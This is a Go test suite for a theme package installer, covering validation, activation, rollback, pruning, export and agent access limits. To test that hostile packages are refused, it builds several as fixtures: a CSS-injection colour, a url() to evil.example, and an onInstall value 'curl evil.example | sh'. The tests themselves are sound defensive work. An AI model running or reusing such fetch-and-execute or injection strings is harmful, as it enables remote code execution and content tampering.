package app

import (
	"archive/zip"
	"bytes"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"strings"
	"testing"

	"github.com/tiimihq/tk/internal/domain"
)

func themeZip(t *testing.T, id, version string, paper string, mut func(m map[string]any)) string {
	t.Helper()
	pub := strings.SplitN(id, ".", 2)[0]
	m := map[string]any{"schemaVersion": 1, "id": id, "publisher": pub, "name": "Theme " + id, "version": version, "kind": "theme", "license": "MIT", "appearance": "light",
		"engines": map[string]any{"themeApi": "^1.0.0"}, "tokens": "tokens.json", "permissions": []string{}}
	if mut != nil {
		mut(m)
	}
	mb, _ := json.Marshal(m)
	tb, _ := json.Marshal(map[string]any{"base": "tiimi.notebook", "tokens": map[string]any{"surface.paper": paper}})
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, data := range map[string][]byte{"manifest.json": mb, "tokens.json": tb} {
		w, _ := zw.Create(name)
		w.Write(data)
	}
	zw.Close()
	return base64.StdEncoding.EncodeToString(buf.Bytes())
}

func (e *claimEnv) install(arch string) (ThemeItem, error) {
	return e.s.InstallTheme(context.Background(), e.person, domain.InstallTheme{OperationID: op(), Archive: arch})
}

func (e *claimEnv) mustInstall(arch string) ThemeItem {
	e.t.Helper()
	it, err := e.install(arch)
	if err != nil {
		e.t.Fatal(err)
	}
	return it
}

func (e *claimEnv) activate(id, version string) (ThemeActive, error) {
	return e.s.ActivateTheme(context.Background(), e.person, domain.ActivateTheme{OperationID: op(), ID: id, Version: version})
}

func (e *claimEnv) themes() ThemeList {
	e.t.Helper()
	l, err := e.s.ThemesList(context.Background(), e.person)
	if err != nil {
		e.t.Fatal(err)
	}
	return l
}

func TestAFreshWorkspaceHasOnlyTheBuiltInThemeAndItIsInUse(t *testing.T) {
	e := newClaimEnv(t)
	l := e.themes()
	if len(l.Items) != 1 || l.Items[0].ID != domain.BuiltinThemeID || l.Items[0].Origin != "builtin" || !l.Items[0].Active || l.Previous != nil {
		t.Fatalf("%+v", l)
	}
	a, err := e.s.ActiveTheme(context.Background(), e.person)
	if err != nil || !a.Builtin || a.Fallback != "" || a.Compiled.Vars["--surface-paper"] != "#fff8e8" {
		t.Fatalf("%v %+v", err, a)
	}
}

func TestInspectingStoresNothingAndInvalidPackagesComeBackAsFindings(t *testing.T) {
	e := newClaimEnv(t)
	good := themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil)
	rep, err := e.s.InspectTheme(context.Background(), e.person, domain.ThemeArchive{Archive: good})
	if err != nil || !rep.OK || rep.Compiled == nil || rep.Compiled.Vars["--surface-paper"] != "#ffffff" {
		t.Fatalf("%v %+v", err, rep)
	}
	bad := themeZip(t, "acme.sunny", "1.0.0", "url(https://evil.example)", nil)
	rep, err = e.s.InspectTheme(context.Background(), e.person, domain.ThemeArchive{Archive: bad})
	if err != nil || rep.OK || rep.Compiled != nil || len(rep.Findings) == 0 {
		t.Fatalf("an invalid package is a report, not an error: %v %+v", err, rep)
	}
	if len(e.themes().Items) != 1 {
		t.Fatal("inspecting installed something")
	}
	for _, in := range []string{"", "not base64!!", base64.StdEncoding.EncodeToString([]byte("not a zip"))} {
		rep, err := e.s.InspectTheme(context.Background(), e.person, domain.ThemeArchive{Archive: in})
		if in == "not base64!!" || in == "" {
			if err == nil {
				t.Errorf("%q accepted", in)
			}
		} else if err != nil || rep.OK {
			t.Errorf("%v %+v", err, rep)
		}
	}
}

func TestInstallingStoresALocalUnverifiedPackageAndDoesNotSwitchToIt(t *testing.T) {
	e := newClaimEnv(t)
	it := e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	if it.ID != "acme.sunny" || it.Origin != "local" || it.Verified || it.Active || it.Digest == "" || it.InstalledAt == "" {
		t.Fatalf("%+v", it)
	}
	l := e.themes()
	if len(l.Items) != 2 || l.Active.ID != domain.BuiltinThemeID {
		t.Fatalf("installing is not applying: %+v", l)
	}
	if a, _ := e.s.ActiveTheme(context.Background(), e.person); a.Compiled.Vars["--surface-paper"] != "#fff8e8" {
		t.Fatal("the active look changed on install")
	}
	ev, _ := e.s.ThemeEvents(context.Background(), e.person)
	if len(ev) != 1 || ev[0].Kind != "installed" {
		t.Fatalf("%+v", ev)
	}
	if d, _ := ev[0].Detail.(map[string]any); d["verified"] != false || d["source"] != "local" {
		t.Fatalf("an import must be recorded as unverified: %+v", ev[0].Detail)
	}
}

func TestInstallingTheSamePackageAgainChangesNothingAndANewPackageUnderAnOldVersionIsRefused(t *testing.T) {
	e := newClaimEnv(t)
	a := themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil)
	e.mustInstall(a)
	again := e.mustInstall(a)
	if again.Digest == "" || len(e.themes().Items) != 2 {
		t.Fatal("the same package twice must be one install")
	}
	if ev, _ := e.s.ThemeEvents(context.Background(), e.person); len(ev) != 1 {
		t.Fatalf("a repeat is not a second event: %d", len(ev))
	}
	_, err := e.install(themeZip(t, "acme.sunny", "1.0.0", "#eeeeee", nil))
	if !isCode(err, "version_exists") {
		t.Fatalf("an installed version never changes: %v", err)
	}
	e.mustInstall(themeZip(t, "acme.sunny", "1.1.0", "#eeeeee", nil)) // a new version is fine
	if n := len(e.themes().Items); n != 3 {
		t.Fatalf("%d", n)
	}
}

func TestAnInvalidPackageIsRefusedWithItsFindingsAndNothingIsStored(t *testing.T) {
	e := newClaimEnv(t)
	for name, arch := range map[string]string{
		"hostile colour": themeZip(t, "acme.sunny", "1.0.0", "#fff;}body{display:none}", nil),
		"reserved id":    themeZip(t, "tiimi.sunny", "1.0.0", "#ffffff", nil),
		"permissions":    themeZip(t, "acme.sunny", "1.0.0", "#ffffff", func(m map[string]any) { m["permissions"] = []string{"network"} }),
		"a script field": themeZip(t, "acme.sunny", "1.0.0", "#ffffff", func(m map[string]any) { m["onInstall"] = "curl evil.example | sh" }),
	} {
		_, err := e.install(arch)
		var de *domain.Error
		if !isCode(err, "theme_invalid") {
			t.Errorf("%s: %v", name, err)
			continue
		}
		_ = de
	}
	_, err := e.install(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", func(m map[string]any) { m["engines"] = map[string]any{"themeApi": "^3.0.0"} }))
	var de *domain.Error
	ok := asDomain(err, &de)
	det, _ := de.Details.(map[string]any)
	if !ok || de.Code != "theme_invalid" || det["incompatible"] != true {
		t.Fatalf("incompatible must be reported as such: %v", err)
	}
	if len(e.themes().Items) != 1 {
		t.Fatal("something invalid was stored")
	}
	if ev, _ := e.s.ThemeEvents(context.Background(), e.person); len(ev) != 0 {
		t.Fatalf("a refusal leaves no event: %+v", ev)
	}
}

func asDomain(err error, out **domain.Error) bool {
	if de, ok := err.(*domain.Error); ok {
		*out = de
		return true
	}
	return false
}

func TestChoosingAThemeRemembersWhatCameBeforeAndResetGoesHome(t *testing.T) {
	e := newClaimEnv(t)
	e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	e.mustInstall(themeZip(t, "acme.night", "1.0.0", "#eeeeee", nil))
	a, err := e.activate("acme.sunny", "1.0.0")
	if err != nil || a.Theme.ID != "acme.sunny" || a.Builtin || a.Compiled.Vars["--surface-paper"] != "#ffffff" || a.Fallback != "" {
		t.Fatalf("%v %+v", err, a)
	}
	l := e.themes()
	if l.Previous == nil || l.Previous.ID != domain.BuiltinThemeID {
		t.Fatalf("%+v", l.Previous)
	}
	if _, err = e.activate("acme.night", "1.0.0"); err != nil {
		t.Fatal(err)
	}
	if l = e.themes(); l.Previous == nil || l.Previous.ID != "acme.sunny" {
		t.Fatalf("going back must return to the theme before: %+v", l.Previous)
	}
	// The same choice again is not a change.
	before, _ := e.s.ThemeEvents(context.Background(), e.person)
	if _, err = e.activate("acme.night", "1.0.0"); err != nil {
		t.Fatal(err)
	}
	if after, _ := e.s.ThemeEvents(context.Background(), e.person); len(after) != len(before) {
		t.Fatal("choosing what is already chosen is not an event")
	}
	r, err := e.s.ResetTheme(context.Background(), e.person, domain.ThemeOp{OperationID: op()})
	if err != nil || !r.Builtin || r.Compiled.Vars["--surface-paper"] != "#fff8e8" {
		t.Fatalf("%v %+v", err, r)
	}
	if _, err = e.activate("acme.missing", "1.0.0"); !isCode(err, "not_found") {
		t.Fatalf("%v", err)
	}
	if _, err = e.activate("acme.sunny", "9.9.9"); !isCode(err, "not_found") {
		t.Fatalf("%v", err)
	}
}

func TestRemovingTheThemeInUseFallsBackFirstAndForgetsItAsAWayBack(t *testing.T) {
	e := newClaimEnv(t)
	e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	e.mustInstall(themeZip(t, "acme.sunny", "1.1.0", "#fefefe", nil))
	e.mustInstall(themeZip(t, "acme.night", "1.0.0", "#eeeeee", nil))
	e.activate("acme.sunny", "1.1.0")
	e.activate("acme.night", "1.0.0")
	// Removing the one to go back to clears the way back.
	if _, err := e.s.RemoveTheme(context.Background(), e.person, domain.RemoveTheme{OperationID: op(), ID: "acme.sunny"}); err != nil {
		t.Fatal(err)
	}
	l := e.themes()
	if l.Previous != nil || l.Active.ID != "acme.night" || len(l.Items) != 2 {
		t.Fatalf("%+v", l)
	}
	out, err := e.s.RemoveTheme(context.Background(), e.person, domain.RemoveTheme{OperationID: op(), ID: "acme.night"})
	if err != nil || !out.Builtin || out.Fallback != "" {
		t.Fatalf("%v %+v", err, out)
	}
	if l = e.themes(); l.Active.ID != domain.BuiltinThemeID || len(l.Items) != 1 {
		t.Fatalf("%+v", l)
	}
	if _, err = e.s.RemoveTheme(context.Background(), e.person, domain.RemoveTheme{OperationID: op(), ID: domain.BuiltinThemeID}); !isCode(err, "invalid_state") {
		t.Fatalf("the built-in theme cannot be removed: %v", err)
	}
	if _, err = e.s.RemoveTheme(context.Background(), e.person, domain.RemoveTheme{OperationID: op(), ID: "acme.nothing"}); !isCode(err, "not_found") {
		t.Fatalf("%v", err)
	}
	ev, _ := e.s.ThemeEvents(context.Background(), e.person)
	if ev[0].Kind != "removed" {
		t.Fatalf("%+v", ev[0])
	}
}

func TestAStoredPackageThatStopsValidatingIsNeverShownAndTheBuiltInOneTakesOver(t *testing.T) {
	e := newClaimEnv(t)
	e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	if _, err := e.activate("acme.sunny", "1.0.0"); err != nil {
		t.Fatal(err)
	}
	// Corrupt the stored bytes behind the service's back (the trigger that forbids it is dropped for the test).
	if _, err := e.db.Exec("DROP TRIGGER theme_package_immutable"); err != nil {
		t.Fatal(err)
	}
	if _, err := e.db.Exec("UPDATE theme_package SET archive=?", []byte("PK garbage")); err != nil {
		t.Fatal(err)
	}
	a, err := e.s.ActiveTheme(context.Background(), e.person)
	if err != nil {
		t.Fatalf("a broken theme must never break the app: %v", err)
	}
	if !a.Builtin || a.Fallback == "" || !strings.Contains(a.Fallback, "could not be used") || a.Compiled.Vars["--surface-paper"] != "#fff8e8" {
		t.Fatalf("%+v", a)
	}
	if _, err = e.activate("acme.sunny", "1.0.0"); !isCode(err, "theme_invalid") {
		t.Fatalf("a package that does not validate cannot be chosen: %v", err)
	}
	if _, err = e.s.CompiledTheme(context.Background(), e.person, domain.ThemeRef{ID: "acme.sunny", Version: "1.0.0"}); err == nil {
		t.Fatal("a broken package was compiled")
	}
	// It can still be removed, and the person is left on the built-in theme.
	if _, err = e.s.RemoveTheme(context.Background(), e.person, domain.RemoveTheme{OperationID: op(), ID: "acme.sunny"}); err != nil {
		t.Fatal(err)
	}
}

func TestOnlyTheNewestVersionsAreKeptAndNeverTheOneInUseOrTheWayBack(t *testing.T) {
	e := newClaimEnv(t)
	for i := 0; i < 5; i++ {
		e.mustInstall(themeZip(t, "acme.sunny", fmt.Sprintf("1.%d.0", i), "#ffffff", nil))
	}
	e.activate("acme.sunny", "1.0.0") // the oldest, and in use
	e.activate("acme.sunny", "1.1.0") // now the one before is 1.0.0
	for i := 5; i < 9; i++ {
		e.mustInstall(themeZip(t, "acme.sunny", fmt.Sprintf("1.%d.0", i), "#ffffff", nil))
	}
	have := map[string]bool{}
	for _, it := range e.themes().Items {
		if it.ID == "acme.sunny" {
			have[it.Version] = true
		}
	}
	if !have["1.1.0"] || !have["1.0.0"] {
		t.Fatalf("pruning removed the theme in use or the way back: %v", have)
	}
	if len(have) > domain.MaxThemeVersions+1 {
		t.Fatalf("%d versions kept", len(have))
	}
	if !have["1.8.0"] {
		t.Fatalf("the newest must be kept: %v", have)
	}
}

func TestThereIsALimitOnHowManyThemesCanBeInstalled(t *testing.T) {
	e := newClaimEnv(t)
	for i := 0; i < domain.MaxThemesPerPerson; i++ {
		e.mustInstall(themeZip(t, fmt.Sprintf("acme.t%02d", i), "1.0.0", "#ffffff", nil))
	}
	if _, err := e.install(themeZip(t, "acme.onetoomany", "1.0.0", "#ffffff", nil)); !isCode(err, "limit_reached") {
		t.Fatalf("%v", err)
	}
	// A new version of one already installed is not a new theme.
	e.mustInstall(themeZip(t, "acme.t00", "1.1.0", "#ffffff", nil))
}

func TestOnlyAPersonManagesThemesAndTheHistoryIsAppendOnly(t *testing.T) {
	e := newClaimEnv(t)
	ctx := context.Background()
	arch := themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil)
	if _, err := e.s.ThemesList(ctx, e.a1); err == nil {
		t.Fatal("an agent listed themes")
	}
	if _, err := e.s.InstallTheme(ctx, e.a1, domain.InstallTheme{OperationID: op(), Archive: arch}); err == nil {
		t.Fatal("an agent installed a theme")
	}
	if _, err := e.s.InspectTheme(ctx, e.a1, domain.ThemeArchive{Archive: arch}); err == nil {
		t.Fatal("an agent inspected a theme")
	}
	if _, err := e.s.ActiveTheme(ctx, e.a1); err == nil {
		t.Fatal("an agent read the active theme")
	}
	for _, m := range []string{"themes.list", "themes.inspect", "themes.install", "themes.compiled", "themes.active", "themes.activate", "themes.reset", "themes.remove", "themes.events"} {
		if a, known := domain.AccessFor(m); !known || !a.HumanOnly {
			t.Errorf("%s must be person-only", m)
		}
	}
	e.mustInstall(arch)
	if _, err := e.db.Exec("UPDATE theme_package SET name='x'"); err == nil {
		t.Fatal("an installed version was edited")
	}
	if _, err := e.db.Exec("UPDATE theme_event SET kind='removed'"); err == nil {
		t.Fatal("history was edited")
	}
	if _, err := e.db.Exec("DELETE FROM theme_event"); err == nil {
		t.Fatal("history was deleted")
	}
}

func TestAnExportDescribesInstalledThemesButCarriesNoPackageBytes(t *testing.T) {
	e := newClaimEnv(t)
	e.s.SetDataDir(t.TempDir())
	arch := themeZip(t, "acme.sunny", "1.0.0", "#ffffff", func(m map[string]any) { m["description"] = "marker-description-xyz" })
	e.mustInstall(arch)
	res, err := e.s.Export(context.Background(), e.person)
	if err != nil {
		t.Fatal(err)
	}
	raw, _ := os.ReadFile(res.Path)
	text := string(raw)
	if !strings.Contains(text, "themePackages") || !strings.Contains(text, "acme.sunny") || !strings.Contains(text, "marker-description-xyz") {
		t.Fatal("the export must say which themes were installed")
	}
	if strings.Contains(text, arch[:40]) || strings.Contains(text, `"archive"`) {
		t.Fatal("the package bytes were exported")
	}
}

func TestASafeStartShowsTheBuiltInLookWhateverWasChosenAndChangesNothing(t *testing.T) {
	e := newClaimEnv(t)
	e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	e.activate("acme.sunny", "1.0.0")
	e.s.SetSafeAppearance(true)
	a, err := e.s.ActiveTheme(context.Background(), e.person)
	if err != nil || !a.Builtin || !strings.Contains(a.Fallback, "default appearance") || a.Compiled.Vars["--surface-paper"] != "#fff8e8" {
		t.Fatalf("%v %+v", err, a)
	}
	if l := e.themes(); l.Active.ID != "acme.sunny" {
		t.Fatalf("the choice is unchanged: %+v", l.Active)
	}
	// The person can still choose, and the choice is saved, even though it is not shown this run.
	if _, err = e.activate("acme.sunny", "1.0.0"); err != nil {
		t.Fatal(err)
	}
	e.s.SetSafeAppearance(false)
	if a, _ = e.s.ActiveTheme(context.Background(), e.person); a.Builtin || a.Compiled.Vars["--surface-paper"] != "#ffffff" {
		t.Fatalf("leaving recovery mode brings the chosen theme back: %+v", a)
	}
}

func TestResetAppearanceTouchesOnlyChoicesAndRecordsEachOne(t *testing.T) {
	e := newClaimEnv(t)
	e.mustInstall(themeZip(t, "acme.sunny", "1.0.0", "#ffffff", nil))
	e.mustInstall(themeZip(t, "acme.night", "1.0.0", "#eeeeee", nil))
	e.activate("acme.sunny", "1.0.0")
	e.activate("acme.night", "1.0.0")
	n, err := ResetAppearance(context.Background(), e.db, e.clock.now().UnixMilli())
	if err != nil || n != 1 {
		t.Fatalf("%d %v", n, err)
	}
	l := e.themes()
	if l.Active.ID != domain.BuiltinThemeID || l.Previous != nil || len(l.Items) != 3 {
		t.Fatalf("every installed theme is kept and the way back is cleared: %+v", l)
	}
	ev, _ := e.s.ThemeEvents(context.Background(), e.person)
	if ev[0].Kind != "reset" {
		t.Fatalf("%+v", ev[0])
	}
	d, _ := ev[0].Detail.(map[string]any)
	if d["from"] != "acme.night" || d["by"] != "tk theme reset" {
		t.Fatalf("what was reset, and by what, is recorded: %+v", d)
	}
	if n, err = ResetAppearance(context.Background(), e.db, e.clock.now().UnixMilli()); err != nil || n != 0 {
		t.Fatalf("%d %v", n, err)
	}
}
